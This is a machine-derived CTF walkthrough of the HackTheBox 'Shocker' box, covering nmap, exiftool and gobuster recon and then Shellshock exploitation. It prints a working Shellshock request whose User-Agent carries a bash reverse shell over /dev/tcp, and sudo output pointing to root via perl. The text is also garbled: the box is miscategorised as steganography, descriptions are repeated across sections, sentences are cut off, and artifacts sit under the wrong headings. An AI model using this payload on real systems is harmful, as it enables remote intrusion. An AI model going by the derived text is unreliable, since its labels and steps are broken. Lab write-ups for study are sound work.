# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-695EDD336648D707`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Shocker/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Shocker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `metadata_analysis`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -o Shocker.nmap When we go here, it's just some text sayigng "Don't Bug Me!" along with an image. The source code isn't super interesting either Strangely, ssh is running on port 2222

## Concept

nmap -sC -sV {target_ip} -o Shocker.nmap When we go here, it's just some text sayigng "Don't Bug Me!" along with an image. The source code isn't super interesting either Strangely, ssh is running on port 2222

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- exiftool
- gobuster
- gobuster script search

## Tools

nmap, gobuster, dirb, nikto, burpsuite, wget, netcat, file, exiftool, tcpdump

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Shocker.nmap When we go here, it's just some text sayigng "Don't Bug Me!" along with an image. The source code isn't super interesting either Strangely, ssh is running on port 2222

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-24 16:39 EST
Nmap scan report for {target_ip}
Host is up (0.079s latency).
Not shown: 998 closed ports
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 21.37 seconds

### analysis: exiftool

Just because there was an image, I wanted to see if I could get any interesting context from that Download the image by running wget "http://{target_ip}/bug.jpg" -O "bug.jpg" Run exiftool bug.jpg

```bash
ExifTool Version Number         : 12.09
File Name                       : bug.jpg
Directory                       : .
File Size                       : 36 kB
File Modification Date/Time     : 2014:09:25 14:16:14-04:00
File Access Date/Time           : 2020:11:24 16:41:57-05:00
File Inode Change Date/Time     : 2020:11:24 16:41:57-05:00
File Permissions                : rw-r--r--
File Type                       : JPEG
File Type Extension             : jpg
MIME Type                       : image/jpeg
JFIF Version                    : 1.01
Resolution Unit                 : None
X Resolution                    : 1
Y Resolution                    : 1
Comment                         : CREATOR: gd-jpeg v1.0 (using IJG JPEG v62), quality = 90.
Image Width                     : 820
Image Height                    : 420
Encoding Process                : Baseline DCT, Huffman coding
Bits Per Sample                 : 8
Color Components                : 3
Y Cb Cr Sub Sampling            : YCbCr4:2:0 (2 2)
Image Size                      : 820x420
Megapixels                      : 0.344
```

### analysis: gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -o gobusterScan.txt However, we did get /cgi-bin/,which might be indicative of a shellshock exploit ("Shocker"... get it?)

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        10
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/24 16:46:16 Starting gobuster
===============================================================
/.hta (Status: 403)
/.htaccess (Status: 403)
/.htpasswd (Status: 403)
/cgi-bin/ (Status: 403)
/index.html (Status: 200)
/server-status (Status: 403)
===============================================================
2020/11/24 16:46:45 Finished
===============================================================

### analysis: gobuster script search

gobuster dir -u http://{target_ip}/cgi-bin/ -w /usr/share/wordlists/dirb/common.txt -x sh, py, pl -o gobusterScan.txt

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/cgi-bin/
[+] Threads:        10
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Extensions:     sh,
[+] Timeout:        10s
===============================================================
2020/11/24 18:07:05 Starting gobuster
===============================================================
/.hta (Status: 403)
/.hta.sh (Status: 403)
/.hta. (Status: 403)
/.htaccess (Status: 403)
/.htaccess. (Status: 403)
/.htaccess.sh (Status: 403)
/.htpasswd (Status: 403)
/.htpasswd. (Status: 403)
/.htpasswd.sh (Status: 403)
/user.sh (Status: 200)
===============================================================
2020/11/24 18:08:29 Finished
=============================

### analysis: Burpsuite

If we turn on our proxy pointing to localhost and turn intercept on in burpsuite, we can intercept traffic from the website Going to /cgi-bin/user.sh we can intercept the get request and press CTRL+R to send that to the repeater This is where we can edit the request In the "User-Agent" section, we can type in some code Using the shellshock vulnerability, we can write () { :;}; /bin/bash -c '' To test out if code execution works, let's send the code ping {target_ip} and run tcpdump -i tun0 (repla

Documented artifact:
GET /cgi-bin/user.sh HTTP/1.1
Host: {target_ip}
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: () { :;}; /bin/bash -c '/bin/bash -i >& /dev/tcp/{target_ip}/1337 0>&1'
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9,ca;q=0.8
Connection: close

**Expected:** shows us that we're getting pinged Now let's get a reverse shell.

### analysis: Burpsuite (command 2)

If we turn on our proxy pointing to localhost and turn intercept on in burpsuite, we can intercept traffic from the website Going to /cgi-bin/user.sh we can intercept the get request and press CTRL+R to send that to the repeater This is where we can edit the request In the "User-Agent" section, we can type in some code Using the shellshock vulnerability, we can write () { :;}; /bin/bash -c '' To test out if code execution works, let's send the code ping {target_ip} and run tcpdump -i tun0 (repla

Documented artifact:
Matching Defaults entries for shelly on Shocker:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User shelly may run the following commands on Shocker:
    (root) NOPASSWD: /usr/bin/perl

**Expected:** shows us that we're getting pinged Now let's get a reverse shell.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Shocker/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Shocker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
